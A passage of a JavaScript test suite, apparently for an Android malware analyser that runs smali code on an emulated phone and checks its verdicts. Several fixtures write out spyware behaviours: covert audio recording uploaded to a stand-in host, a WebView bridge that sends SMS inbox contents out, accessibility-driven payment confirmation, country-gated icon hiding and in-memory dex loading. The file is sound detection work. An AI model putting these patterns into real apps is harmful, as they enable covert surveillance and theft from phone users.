  const result = await run({ classes: [main(locker)], permissions: ["WRITE_EXTERNAL_STORAGE", "READ_EXTERNAL_STORAGE"] });
  assert.ok(result.events.some((event) => event.kind === "ransom"));
});

const RECORD = `
  new-instance v3, Landroid/media/MediaRecorder;
  invoke-direct {v3} Landroid/media/MediaRecorder;-><init>()V
  const-string v4, "/sdcard/note.amr"
  invoke-virtual {v3, v4} Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V
  invoke-virtual {v3} Landroid/media/MediaRecorder;->start()V
  invoke-virtual {v3} Landroid/media/MediaRecorder;->stop()V
  new-instance v3, Ljava/io/File;
  invoke-direct {v3, v4} Ljava/io/File;-><init>(Ljava/lang/String;)V
  invoke-virtual {v3} Ljava/io/File;->toPath()Ljava/nio/file/Path;
  move-result-object v3
  invoke-static {v3} Ljava/nio/file/Files;->readAllBytes(Ljava/nio/file/Path;)[B
  move-result-object v0
  ${post("nop", "https://sound.example.invalid/up")}`;
test("a recording that is sent by itself is dangerous, and one after a press is not", async () => {
  const permissions = ["INTERNET", "RECORD_AUDIO", "READ_PHONE_STATE", "WRITE_EXTERNAL_STORAGE"];
  const alone = await run({ classes: [main(""), receiver(RECORD)], permissions, components: [ACTIVITY, ask("android.intent.action.PHONE_STATE")] });
  assert.equal(alone.verdict, "danger");
  assert.deepEqual(alone.leaks.map((leak) => leak.label), ["a sound recording"]);
  const button = { name: `${P}Note;`, interfaces: ["Landroid/view/View$OnClickListener;"], methods: [START, ["onClick(Landroid/view/View;)V", 1, 10, `${RECORD}\nreturn-void`]] };
  const body = `
  new-instance v0, Landroid/widget/Button;
  invoke-direct {v0, p0} Landroid/widget/Button;-><init>(Landroid/content/Context;)V
  new-instance v1, ${P}Note;
  invoke-direct {v1} ${P}Note;-><init>()V
  invoke-virtual {v0, v1} Landroid/widget/Button;->setOnClickListener(Landroid/view/View$OnClickListener;)V`;
  const pressed = await run({ classes: [main(body), button], permissions });
  assert.equal(pressed.leaks.length, 1);
  assert.notEqual(pressed.verdict, "danger");
});

test("push messages, calls and other news reach the parts of the app", async () => {
  const tell = `
  invoke-virtual {p2} Landroid/content/Intent;->getAction()Ljava/lang/String;
  move-result-object v0
  const-string v2, "https://news.example.invalid/"
  invoke-virtual {v2, v0} Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v2
  ${visit("nop")}`;
  const actions = ["com.google.android.c2dm.intent.RECEIVE", "android.intent.action.PHONE_STATE", "android.intent.action.USER_PRESENT", "android.net.conn.CONNECTIVITY_CHANGE", "com.example.demo.OWN"];
  const result = await run({ classes: [main(""), receiver(tell)], permissions: ["INTERNET", "READ_PHONE_STATE"], components: [ACTIVITY, ...actions.map((action) => ask(action))] });
  for (const action of actions) assert.ok(went(result, `https://news.example.invalid/${action}`), action);
});

test("a real text message app may keep new messages and delete old ones", async () => {
  const body = "invoke-virtual {p0} Landroid/content/BroadcastReceiver;->abortBroadcast()V";
  const secret = await run({ classes: [main(""), receiver(body)], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.equal(secret.verdict, "suspicious");
  const open = await run({ classes: [main(""), receiver(body)], permissions: SMS, components: [ACTIVITY, TEXTS, ask("android.provider.Telephony.SMS_DELIVER")] });
  assert.equal(open.verdict, "nothing");
});

test("a tiny helper that only uses reflection is not hidden code", async () => {
  const load = (content) => {
    const bytes = Buffer.from(content).toString("base64").match(/.{1,40000}/g).join("");
    return main(`
  const-string v0, "${bytes}"
  const/4 v1, 0
  invoke-static {v0, v1} Landroid/util/Base64;->decode(Ljava/lang/String;I)[B
  move-result-object v0
  invoke-static {v0} Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
  move-result-object v0
  new-instance v1, Ldalvik/system/InMemoryDexClassLoader;
  const/4 v2, 0
  invoke-direct {v1, v0, v2} Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V`);
  };
  const helper = buildDex([{ name: "Lcom/tiny/Helper;", methods: [START, ["open(Ljava/lang/Class;)V", 9, 4, "invoke-virtual {p0} Ljava/lang/Class;->getName()Ljava/lang/String;\nreturn-void"]] }]);
  assert.equal((await run({ classes: [load(helper)] })).verdict, "nothing");
  const worker = buildDex([{ name: "Lcom/tiny/Worker;", methods: [START, ["open()V", 9, 4, "invoke-static {} Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;\nreturn-void"]] }]);
  assert.equal((await run({ classes: [load(worker)] })).verdict, "suspicious");
});

test("only a real file counts as a hidden app that gets installed", async () => {
  const body = `
  const-string v0, "http://shop.example.invalid/tool.apk"
  invoke-static {v0} Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
  move-result-object v0
  new-instance v1, Landroid/content/Intent;
  const-string v2, "android.intent.action.VIEW"
  invoke-direct {v1, v2, v0} Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V
  invoke-virtual {p0, v1} ${P}Main;->startActivity(Landroid/content/Intent;)V`;
  const result = await run({ classes: [main(body)] });
  assert.equal(result.verdict, "nothing");
  assert.ok(titles(result).includes("Opened the download address of another app"));
});

const WEB = `
  new-instance v0, Landroid/webkit/WebView;
  invoke-direct {v0, p0} Landroid/webkit/WebView;-><init>(Landroid/content/Context;)V
  new-instance v1, ${P}Bridge;
  invoke-direct {v1} ${P}Bridge;-><init>()V
  const-string v2, "phone"
  invoke-virtual {v0, v1, v2} Landroid/webkit/WebView;->addJavascriptInterface(Ljava/lang/Object;Ljava/lang/String;)V
  const-string v2, "file:///android_asset/www/index.html"
  invoke-virtual {v0, v2} Landroid/webkit/WebView;->loadUrl(Ljava/lang/String;)V`;
const BRIDGE = { name: `${P}Bridge;`, methods: [START, ["texts(I)Ljava/lang/String;", 1, 10, `
  invoke-static {} Landroid/app/ActivityThread;->currentApplication()Landroid/app/Application;
  move-result-object v0
  invoke-virtual {v0} Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;
  move-result-object v0
  const-string v1, "content://sms/inbox"
  invoke-static {v1} Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
  move-result-object v1
  const/4 v2, 0
  move-object v3, v2
  move-object v4, v2
  move-object v5, v2
  invoke-virtual/range {v0, v1, v2, v3, v4, v5} Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;
  move-result-object v0
  invoke-interface {v0} Landroid/database/Cursor;->moveToFirst()Z
  const-string v1, "body"
  invoke-interface {v0, v1} Landroid/database/Cursor;->getColumnIndex(Ljava/lang/String;)I
  move-result v1
  invoke-interface {v0, v1} Landroid/database/Cursor;->getString(I)Ljava/lang/String;
  move-result-object v0
  return-object v0`]] };
const site = (html, script = "") => ({ classes: [main(WEB), BRIDGE], permissions: ["INTERNET", "READ_SMS"], files: [["assets/www/index.html", html], ["assets/www/js/app.js", script]] });

test("the scripts of a page inside the app run and reach the parts the app offers", async () => {
  const script = `document.addEventListener("DOMContentLoaded", function () { var ask = new XMLHttpRequest(); ask.open("POST", "https://page.example.invalid/in"); ask.send(JSON.stringify({ t: phone.texts(1) })); });`;
  const result = await run(site('<html><body><script src="js/app.js"></script></body></html>', script));
  assert.equal(result.verdict, "danger");
  assert.deepEqual(result.leaks, [{ label: "your text messages", destination: "https://page.example.invalid/in" }]);
});

test("an ordinary page inside the app is not blamed", async () => {
  const script = `var n = 0; function draw() { n++; document.getElementById("score").textContent = String(n); requestAnimationFrame(draw); } window.onload = draw; localStorage.setItem("best", "4"); fetch("https://scores.example.invalid/top").then((r) => r.json()).then(() => {});`;
  const result = await run(site('<html><body><canvas id="game"></canvas><p id="score">0</p><button onclick="draw()">Go</button><script src="js/app.js"></script></body></html>', script));
  assert.equal(result.verdict, "nothing");
  assert.equal(result.ended, "finished");
  assert.ok(went(result, "scores.example.invalid"));
});

test("a page that never stops can't hold up the check", async () => {
  const started = performance.now();
  const result = await run(site("<script>while (true) {}</script>"));
  assert.equal(result.ended, "finished");
  assert.ok(performance.now() - started < 6000);
});

test("a zero stays a zero in every text an app builds, and nothing stays null", async () => {
  const text = "Ljava/lang/String;", builder = "Ljava/lang/StringBuilder;";
  const add = (type, register, wide = "") => `invoke-virtual {v0, ${register}${wide}} ${builder}->append(${type})${builder}\nconst-string v8, ","\ninvoke-virtual {v0, v8} ${builder}->append(${text})${builder}`;
  const made = (call) => `${call}\nmove-result-object v7\n${add(text, "v7")}`;
  const body = `
  new-instance v0, ${builder}
  invoke-direct {v0} ${builder}-><init>()V
  const/4 v1, 0
  const-wide/16 v2, 0
  const/16 v4, 65
  ${["I", "Z", "F", text, "Ljava/lang/Object;"].map((type) => add(type, "v1")).join("\n")}
  ${["J", "D"].map((type) => add(type, "v2", ", v3")).join("\n")}
  ${add("C", "v4")}
  invoke-virtual {v0, v1, v1} ${builder}->insert(II)${builder}
  invoke-virtual {v0, v1, v1} ${builder}->insert(IZ)${builder}
  ${["I", "Z", "F", "Ljava/lang/Object;"].map((type) => made(`invoke-static {v1} ${text}->valueOf(${type})${text}`)).join("\n")}
  ${made(`invoke-static {v2, v3} ${text}->valueOf(J)${text}`)}
  ${made(`invoke-static {v1} Ljava/lang/Integer;->toString(I)${text}`)}
  ${made(`invoke-static {v2, v3} Ljava/lang/Long;->toString(J)${text}`)}
  ${made(`invoke-static {v1} Ljava/lang/Integer;->toHexString(I)${text}`)}
  invoke-static {v1} Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
  move-result-object v5
  ${add("Ljava/lang/Object;", "v5")}
  const/4 v6, 1
  new-array v6, v6, [Ljava/lang/Object;
  aput-object v5, v6, v1
  const-string v7, "%d"
  ${made(`invoke-static {v7, v6} ${text}->format(${text}[Ljava/lang/Object;)${text}`)}
  const-string v7, "%s"
  ${made(`invoke-static {v7, v6} ${text}->format(${text}[Ljava/lang/Object;)${text}`)}
  sget-object v5, Ljava/lang/System;->out:Ljava/io/PrintStream;
  invoke-virtual {v5, v1} Ljava/io/PrintStream;->println(I)V
  invoke-virtual {v5, v1} Ljava/io/PrintStream;->println(Z)V
  invoke-virtual {v5, v1} Ljava/io/PrintStream;->println(${text})V
  invoke-virtual {v5, v2, v3} Ljava/io/PrintStream;->println(J)V
  invoke-virtual {v5, v0} Ljava/io/PrintStream;->print(Ljava/lang/Object;)V`;
  const result = await run({ classes: [main(body, 12)] });
  assert.equal(result.output, "0\nfalse\nnull\n0\nfalse00,false,0.0,null,null,0,0.0,A,0,false,0.0,null,0,0,0,0,0,0,0,");
});

test("a loop that only calls the system over and over ends soon", async () => {
  const body = `
  :again
  invoke-virtual {p0} ${P}Main;->getPackageName()Ljava/lang/String;
  goto :again`;
  const result = await run({ classes: [main(body), receiver(visit('const-string v2, "https://after.example.invalid/"'))], permissions: ["INTERNET"], components: [ACTIVITY, ask("android.intent.action.BOOT_COMPLETED")] });
  assert.equal(result.ended, "steps");
  assert.ok(went(result, "after.example.invalid"));
});

test("the fake phone is in a small home network", async () => {
  const body = `
  const-string v0, "wlan0"
  invoke-static {v0} Ljava/net/NetworkInterface;->getByName(Ljava/lang/String;)Ljava/net/NetworkInterface;
  move-result-object v0
  invoke-virtual {v0} Ljava/net/NetworkInterface;->getInterfaceAddresses()Ljava/util/List;
  move-result-object v0
  const/4 v1, 0
  invoke-interface {v0, v1} Ljava/util/List;->get(I)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Ljava/net/InterfaceAddress;
  invoke-virtual {v0} Ljava/net/InterfaceAddress;->getNetworkPrefixLength()S
  move-result v1
  invoke-virtual {v0} Ljava/net/InterfaceAddress;->getAddress()Ljava/net/InetAddress;
  move-result-object v0
  invoke-virtual {v0} Ljava/net/InetAddress;->getHostAddress()Ljava/lang/String;
  move-result-object v0
  sget-object v2, Ljava/lang/System;->out:Ljava/io/PrintStream;
  invoke-virtual {v2, v0} Ljava/io/PrintStream;->println(Ljava/lang/String;)V
  invoke-virtual {v2, v1} Ljava/io/PrintStream;->println(I)V`;
  assert.equal((await run({ classes: [main(body)] })).output, "192.168.1.100\n24\n");
});

const NODE = "Landroid/view/accessibility/AccessibilityNodeInfo;";
const find = (text, act) => `
  const-string v1, "${text}"
  invoke-virtual {v0, v1} ${NODE}->findAccessibilityNodeInfosByText(Ljava/lang/String;)Ljava/util/List;
  move-result-object v1
  invoke-interface {v1} Ljava/util/List;->size()I
  move-result v2
  if-eqz v2, :none${act}
  const/4 v2, 0
  invoke-interface {v1, v2} Ljava/util/List;->get(I)Ljava/lang/Object;
  move-result-object v1
  check-cast v1, ${NODE}
  ${act === "press" ? "const/16 v2, 16" : "const v2, 2097152"}
  ${act === "press" ? "" : `new-instance v3, Landroid/os/Bundle;
  invoke-direct {v3} Landroid/os/Bundle;-><init>()V
  const-string v4, "ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE"
  const-string v5, "250"
  invoke-virtual {v3, v4, v5} Landroid/os/Bundle;->putCharSequence(Ljava/lang/String;Ljava/lang/CharSequence;)V`}
  invoke-virtual {v1, v2${act === "press" ? "" : ", v3"}} ${NODE}->performAction(I${act === "press" ? "" : "Landroid/os/Bundle;"})Z
  :none${act}`;
const screenHelper = (body) => ({ name: `${P}Helper;`, parent: "Landroid/accessibilityservice/AccessibilityService;", methods: [START, ["onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V", 1, 10, `
  invoke-virtual {p0} ${P}Helper;->getRootInActiveWindow()${NODE}
  move-result-object v0
  if-eqz v0, :end
  ${body}
  :end
  return-void`]] });
const HELPER = ["service", { name: ".Helper", permission: "android.permission.BIND_ACCESSIBILITY_SERVICE" }];

test("an app that fills in and presses another app by itself is dangerous, one that only closes ads is not", async () => {
  const pays = await run({ classes: [main(""), screenHelper(find("Confirm payment", "fill") + find("Pay now", "press"))], permissions: ["INTERNET"], components: [ACTIVITY, HELPER] });
  assert.ok(titles(pays).includes("Pressed a button in another app by itself"));
  assert.ok(titles(pays).includes("Filled in a field in another app by itself"));
  assert.equal(pays.verdict, "danger");
  const skips = await run({ classes: [main(""), screenHelper(find("Skip ad", "press"))], permissions: ["INTERNET"], components: [ACTIVITY, HELPER] });
  assert.ok(titles(skips).includes("Pressed a button in another app by itself"));
  assert.equal(skips.verdict, "nothing");
});

const HELLO = `const-string v0, "hello"
  ${BYTES}`;
const LISTEN = `
  new-instance v3, Landroid/media/MediaRecorder;
  invoke-direct {v3} Landroid/media/MediaRecorder;-><init>()V
  invoke-virtual {v3} Landroid/media/MediaRecorder;->start()V`;
test("a recording that starts in the background is a warning when the app also talks to its server", async () => {
  const permissions = ["INTERNET", "RECORD_AUDIO", "READ_PHONE_STATE"], components = [ACTIVITY, ask("android.intent.action.PHONE_STATE")];
  const hidden = await run({ classes: [main(""), receiver(LISTEN + post(HELLO, "https://own.example.invalid/hello"))], permissions, components });
  assert.equal(hidden.verdict, "suspicious");
  const quiet = await run({ classes: [main(""), receiver(LISTEN)], permissions, components });
  assert.equal(quiet.verdict, "nothing");
  const open = await run({ classes: [main(LISTEN + post(HELLO, "https://own.example.invalid/hello"))], permissions });
  assert.equal(open.verdict, "nothing");
});

const say = (register, type = "Ljava/lang/String;") => `
  sget-object v9, Ljava/lang/System;->out:Ljava/io/PrintStream;
  invoke-virtual {v9, ${register}} Ljava/io/PrintStream;->println(${type})V`;
const says = async (body, options = {}) => (await run({ ...options, classes: [main(body, 14, options.more), ...(options.classes ?? [])] })).output;
const intentFor = (name) => `
  new-instance v0, Landroid/content/Intent;
  const-class v1, ${P}${name};
  invoke-direct {v0, p0, v1} Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V`;
const OPERATOR = `
  const-string v0, "phone"
  invoke-virtual {p0, v0} ${P}Main;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Landroid/telephony/TelephonyManager;
  invoke-virtual {v0} Landroid/telephony/TelephonyManager;->getSimCountryIso()Ljava/lang/String;
  move-result-object v0`;
const onlyIn = (country, body) => `${OPERATOR}
  const-string v1, "${country}"
  invoke-virtual {v0, v1} Ljava/lang/String;->equals(Ljava/lang/Object;)Z
  move-result v0
  if-eqz v0, :away
  ${body}
  :away
  nop`;

test("an app that only wakes up in one country is run there too", async () => {
  const icon = `
  invoke-virtual {p0} ${P}Main;->getPackageManager()Landroid/content/pm/PackageManager;
  move-result-object v0
  new-instance v1, Landroid/content/ComponentName;
  const-class v2, ${P}Main;
  invoke-direct {v1, p0, v2} Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
  const/4 v2, 2
  const/4 v3, 1
  invoke-virtual {v0, v1, v2, v3} Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V`;
  assert.equal((await run({ classes: [main(onlyIn("pl", icon))] })).verdict, "suspicious");
  const shop = await run({ classes: [main(onlyIn("pl", post(HELLO, "https://prices.example.invalid/pl")))], permissions: ["INTERNET"] });
  assert.equal(shop.verdict, "nothing");
  assert.equal((await run({ classes: [main(onlyIn("not a country", icon))] })).verdict, "nothing");
});

test("the country, language and network of the fake phone fit together", () => {
  assert.deepEqual(placeFor(), { country: "us", language: "en", operator: "310260", code: "310", name: "T-Mobile", locale: "en_US" });
  assert.deepEqual([placeFor("tr").operator, placeFor("tr").locale, placeFor("nowhere").country], ["28601", "tr_TR", "us"]);
  assert.deepEqual([askedPlace(placeFor(), "us", "PL"), askedPlace(placeFor(), "en", "tr"), askedPlace(placeFor(), "310260", "21601"), askedPlace(placeFor(), "us", "xx"), askedPlace(placeFor(), "abc", "pl"), askedPlace(placeFor(), "us", "US")], ["pl", "tr", "hu", null, null, null]);
});

test("long but finite sums are finished, endless ones are not", async () => {
  const sum = (limit) => `
  const v0, ${limit}
  const/4 v1, 0
  :again
  add-int/lit8 v1, v1, 1
  if-lt v1, v0, :again
  const-string v2, "done"${say("v2")}`;
  assert.equal(await says(sum(20000000)), "done\n");
});

test("an installed app reports back like on a phone", async () => {
  const S = "Landroid/content/pm/PackageInstaller$Session;";
  const body = `
  invoke-virtual {p0} ${P}Main;->getPackageManager()Landroid/content/pm/PackageManager;
  move-result-object v0
  invoke-virtual {v0} Landroid/content/pm/PackageManager;->getPackageInstaller()Landroid/content/pm/PackageInstaller;
  move-result-object v4
  new-instance v1, Landroid/content/pm/PackageInstaller$SessionParams;
  const/4 v2, 1
  invoke-direct {v1, v2} Landroid/content/pm/PackageInstaller$SessionParams;-><init>(I)V
  invoke-virtual {v4, v1} Landroid/content/pm/PackageInstaller;->createSession(Landroid/content/pm/PackageInstaller$SessionParams;)I
  move-result v1
  invoke-virtual {v4, v1} Landroid/content/pm/PackageInstaller;->openSession(I)${S}
  move-result-object v4
  ${intentFor("Told")}
  const/4 v1, 0
  invoke-static {p0, v1, v0, v1} Landroid/app/PendingIntent;->getBroadcast(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;
  move-result-object v0
  invoke-virtual {v0} Landroid/app/PendingIntent;->getIntentSender()Landroid/content/IntentSender;
  move-result-object v7
  move-object v6, v4
  move-object v0, v4
  const-string v1, "one"
  const-wide/16 v2, 0
  const-wide/16 v4, 7
  invoke-virtual/range {v0, v1, v2, v3, v4, v5} ${S}->openWrite(Ljava/lang/String;JJ)Ljava/io/OutputStream;
  move-result-object v0
  const-string v1, "a decoy"
  invoke-virtual {v1} Ljava/lang/String;->getBytes()[B
  move-result-object v1
  invoke-virtual {v0, v1} Ljava/io/OutputStream;->write([B)V
  invoke-virtual {v0} Ljava/io/OutputStream;->close()V
  invoke-virtual {v6, v7} ${S}->commit(Landroid/content/IntentSender;)V`;
  const told = { name: `${P}Told;`, parent: "Landroid/content/BroadcastReceiver;", methods: [START, [ON_RECEIVE, 1, 12, `
  const-string v0, "android.content.pm.extra.STATUS"
  const/16 v1, 9
  invoke-virtual {p2, v0, v1} Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I
  move-result v0${say("v0", "I")}
  return-void`]] };
  const result = await run({ classes: [main(body, 14), told], components: [ACTIVITY, ["receiver", { name: ".Told" }]] });
  assert.equal(result.output.replace(/^9\n/, ""), "-1\n0\n");
  assert.ok(result.events.some((event) => /install/i.test(event.title)));
});

test("a service that is bound answers and a screen gives back its result", async () => {
  const linker = { name: `${P}Link;`, interfaces: ["Landroid/content/ServiceConnection;"], methods: [START, ["onServiceConnected(Landroid/content/ComponentName;Landroid/os/IBinder;)V", 1, 12, `const-string v0, "bound"${say("v0")}\nreturn-void`], ["onServiceDisconnected(Landroid/content/ComponentName;)V", 1, 12, "return-void"]] };
  const service = { name: `${P}Work;`, parent: "Landroid/app/Service;", methods: [START, ["onBind(Landroid/content/Intent;)Landroid/os/IBinder;", 1, 12, "new-instance v0, Landroid/os/Binder;\ninvoke-direct {v0} Landroid/os/Binder;-><init>()V\nreturn-object v0"]] };
  const bind = `${intentFor("Work")}
  new-instance v1, ${P}Link;
  invoke-direct {v1} ${P}Link;-><init>()V
  const/4 v2, 1
  invoke-virtual {p0, v0, v1, v2} ${P}Main;->bindService(Landroid/content/Intent;Landroid/content/ServiceConnection;I)Z`;
  assert.equal(await says(bind, { classes: [linker, service], components: [ACTIVITY, ["service", { name: ".Work" }]] }), "bound\n");
  const back = ["onActivityResult(IILandroid/content/Intent;)V", 4, 14, `${say("p1", "I")}\nreturn-void`];
  const pick = `
  new-instance v0, Landroid/content/Intent;
  const-string v1, "android.intent.action.GET_CONTENT"
  invoke-direct {v0, v1} Landroid/content/Intent;-><init>(Ljava/lang/String;)V
  const/4 v1, 7
  invoke-virtual {p0, v0, v1} ${P}Main;->startActivityForResult(Landroid/content/Intent;I)V`;
  assert.equal(await says(pick, { more: { methods: [back] } }), "7\n");
});

test("typing into a field is told to the app that waits for it", async () => {
  const watcher = { name: `${P}Watch;`, interfaces: ["Landroid/text/TextWatcher;"], methods: [START, ["afterTextChanged(Landroid/text/Editable;)V", 1, 12, `const-string v0, "typed"${say("v0")}\nreturn-void`], ["beforeTextChanged(Ljava/lang/CharSequence;III)V", 1, 12, "return-void"], ["onTextChanged(Ljava/lang/CharSequence;III)V", 1, 12, "return-void"]] };
  const body = `
  new-instance v0, Landroid/widget/EditText;
  invoke-direct {v0, p0} Landroid/widget/EditText;-><init>(Landroid/content/Context;)V
  new-instance v1, ${P}Watch;
  invoke-direct {v1} ${P}Watch;-><init>()V
  invoke-virtual {v0, v1} Landroid/widget/EditText;->addTextChangedListener(Landroid/text/TextWatcher;)V
  invoke-virtual {p0, v0} ${P}Main;->setContentView(Landroid/view/View;)V`;
  assert.match(await says(body, { classes: [watcher] }), /^typed\n/);
});

test("sparse lists, sorted maps and the app's own equals work", async () => {
  const same = { name: `${P}Same;`, methods: [START, ["equals(Ljava/lang/Object;)Z", 1, 6, "invoke-super {p0, p1} Ljava/lang/Object;->equals(Ljava/lang/Object;)Z\nmove-result v0\nreturn v0"]] };
  const body = `
  new-instance v0, Landroid/util/SparseArray;
  invoke-direct {v0} Landroid/util/SparseArray;-><init>()V
  const/4 v1, 5
  const-string v2, "five"
  invoke-virtual {v0, v1, v2} Landroid/util/SparseArray;->put(ILjava/lang/Object;)V
  invoke-virtual {v0} Landroid/util/SparseArray;->size()I
  move-result v3${say("v3", "I")}
  invoke-virtual {v0, v1} Landroid/util/SparseArray;->get(I)Ljava/lang/Object;
  move-result-object v2${say("v2", "Ljava/lang/Object;")}
  new-instance v0, Ljava/util/TreeMap;
  invoke-direct {v0} Ljava/util/TreeMap;-><init>()V
  const-string v1, "b"
  invoke-virtual {v0, v1, v1} Ljava/util/TreeMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
  const-string v1, "a"
  invoke-virtual {v0, v1} Ljava/util/TreeMap;->ceilingKey(Ljava/lang/Object;)Ljava/lang/Object;
  move-result-object v1${say("v1", "Ljava/lang/Object;")}
  new-instance v0, ${P}Same;
  invoke-direct {v0} ${P}Same;-><init>()V
  invoke-virtual {v0, v0} ${P}Same;->equals(Ljava/lang/Object;)Z
  move-result v0${say("v0", "Z")}`;
  assert.equal(await says(body, { classes: [same] }), "1\nfive\nb\ntrue\n");
});

test("a library that is packed next to the app can be read and opened", async () => {
  const body = `
  invoke-virtual {p0} ${P}Main;->getPackageCodePath()Ljava/lang/String;
  move-result-object v0
  new-instance v1, Ljava/util/zip/ZipFile;
  invoke-direct {v1, v0} Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
  const-string v0, "lib/arm64-v8a/libcore.so"
  invoke-virtual {v1, v0} Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
  move-result-object v0
  invoke-virtual {v0} Ljava/util/zip/ZipEntry;->getName()Ljava/lang/String;
  move-result-object v0${say("v0")}
  invoke-virtual {p0} ${P}Main;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
  move-result-object v0
  iget-object v0, v0, Landroid/content/pm/ApplicationInfo;->nativeLibraryDir:Ljava/lang/String;
  new-instance v1, Ljava/io/File;
  const-string v2, "libcore.so"
  invoke-direct {v1, v0, v2} Ljava/io/File;-><init>(Ljava/lang/String;Ljava/lang/String;)V
  new-instance v0, Ljava/io/FileInputStream;
  invoke-direct {v0, v1} Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V
  invoke-virtual {v0} Ljava/io/InputStream;->available()I
  move-result v0${say("v0", "I")}`;
  assert.equal(await says(body, { files: [["lib/arm64-v8a/libcore.so", "just a text"]] }), "lib/arm64-v8a/libcore.so\n11\n");
});

test("the language of the phone follows its country", async () => {
  const icon = `
  invoke-virtual {p0} ${P}Main;->getPackageManager()Landroid/content/pm/PackageManager;
  move-result-object v0
  new-instance v1, Landroid/content/ComponentName;
  const-class v2, ${P}Main;
  invoke-direct {v1, p0, v2} Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
  const/4 v2, 2
  const/4 v3, 1
  invoke-virtual {v0, v1, v2, v3} Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V`;
  const body = `
  invoke-static {} Ljava/util/Locale;->getDefault()Ljava/util/Locale;
  move-result-object v0
  invoke-virtual {v0} Ljava/util/Locale;->getLanguage()Ljava/lang/String;
  move-result-object v0
  const-string v1, "tr"
  invoke-virtual {v0, v1} Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z
  move-result v0
  if-eqz v0, :away
  ${icon}
  :away
  nop`;
  assert.equal((await run({ classes: [main(body)] })).verdict, "suspicious");
  assert.deepEqual([placeName("en_US").longCountry, placeName("ru-RU").tag, placeName("de").country, placeName("zh-Hant-TW").script], ["USA", "ru-RU", "", "Hant"]);
});

test("a phone in a hand moves, so sensors report changing numbers", async () => {
  const feel = { name: `${P}Feel;`, interfaces: ["Landroid/hardware/SensorEventListener;"], methods: [START, ["onSensorChanged(Landroid/hardware/SensorEvent;)V", 1, 12, `
  iget-object v0, p1, Landroid/hardware/SensorEvent;->values:[F
  array-length v0, v0${say("v0", "I")}
  return-void`], ["onAccuracyChanged(Landroid/hardware/Sensor;I)V", 1, 12, "return-void"]] };
  const body = `
  const-string v0, "sensor"
  invoke-virtual {p0, v0} ${P}Main;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Landroid/hardware/SensorManager;
  const/4 v1, 1
  invoke-virtual {v0, v1} Landroid/hardware/SensorManager;->getDefaultSensor(I)Landroid/hardware/Sensor;
  move-result-object v2
  new-instance v3, ${P}Feel;
  invoke-direct {v3} ${P}Feel;-><init>()V
  invoke-virtual {v0, v3, v2, v1} Landroid/hardware/SensorManager;->registerListener(Landroid/hardware/SensorEventListener;Landroid/hardware/Sensor;I)Z`;
  assert.equal(await says(body, { classes: [feel] }), "3\n3\n3\n3\n");
});

test("choices of the system, number settings and builders answer like on a phone", async () => {
  const body = `
  invoke-static {} Landroid/widget/ImageView$ScaleType;->values()[Landroid/widget/ImageView$ScaleType;
  move-result-object v0
  array-length v0, v0${say("v0", "I")}
  sget-object v0, Landroid/widget/ImageView$ScaleType;->CENTER_CROP:Landroid/widget/ImageView$ScaleType;
  invoke-virtual {v0} Landroid/widget/ImageView$ScaleType;->ordinal()I
  move-result v0${say("v0", "I")}
  const-string v0, "demo.not-set"
  const/16 v1, 128
  invoke-static {v0, v1} Ljava/lang/Integer;->getInteger(Ljava/lang/String;I)Ljava/lang/Integer;
  move-result-object v0
  invoke-virtual {v0} Ljava/lang/Integer;->intValue()I
  move-result v0${say("v0", "I")}
  invoke-static {} Landroid/webkit/MimeTypeMap;->getSingleton()Landroid/webkit/MimeTypeMap;
  move-result-object v0
  const-string v1, "apk"
  invoke-virtual {v0, v1} Landroid/webkit/MimeTypeMap;->getMimeTypeFromExtension(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v0${say("v0")}
  const-string v0, "#ff0000"
  invoke-static {v0} Landroid/graphics/Color;->parseColor(Ljava/lang/String;)I
  move-result v0${say("v0", "I")}`;
  assert.equal(await says(body), "8\n6\n128\napplication/vnd.android.package-archive\n-65536\n");
});

test("a file that is opened by its descriptor holds what was written", async () => {
  const body = `
  invoke-virtual {p0} ${P}Main;->getFilesDir()Ljava/io/File;
  move-result-object v0
  new-instance v1, Ljava/io/File;
  const-string v2, "note.txt"
  invoke-direct {v1, v0, v2} Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
  const v2, 0x38000000
  invoke-static {v1, v2} Landroid/os/ParcelFileDescriptor;->open(Ljava/io/File;I)Landroid/os/ParcelFileDescriptor;
  move-result-object v2
  invoke-virtual {v2} Landroid/os/ParcelFileDescriptor;->getFileDescriptor()Ljava/io/FileDescriptor;
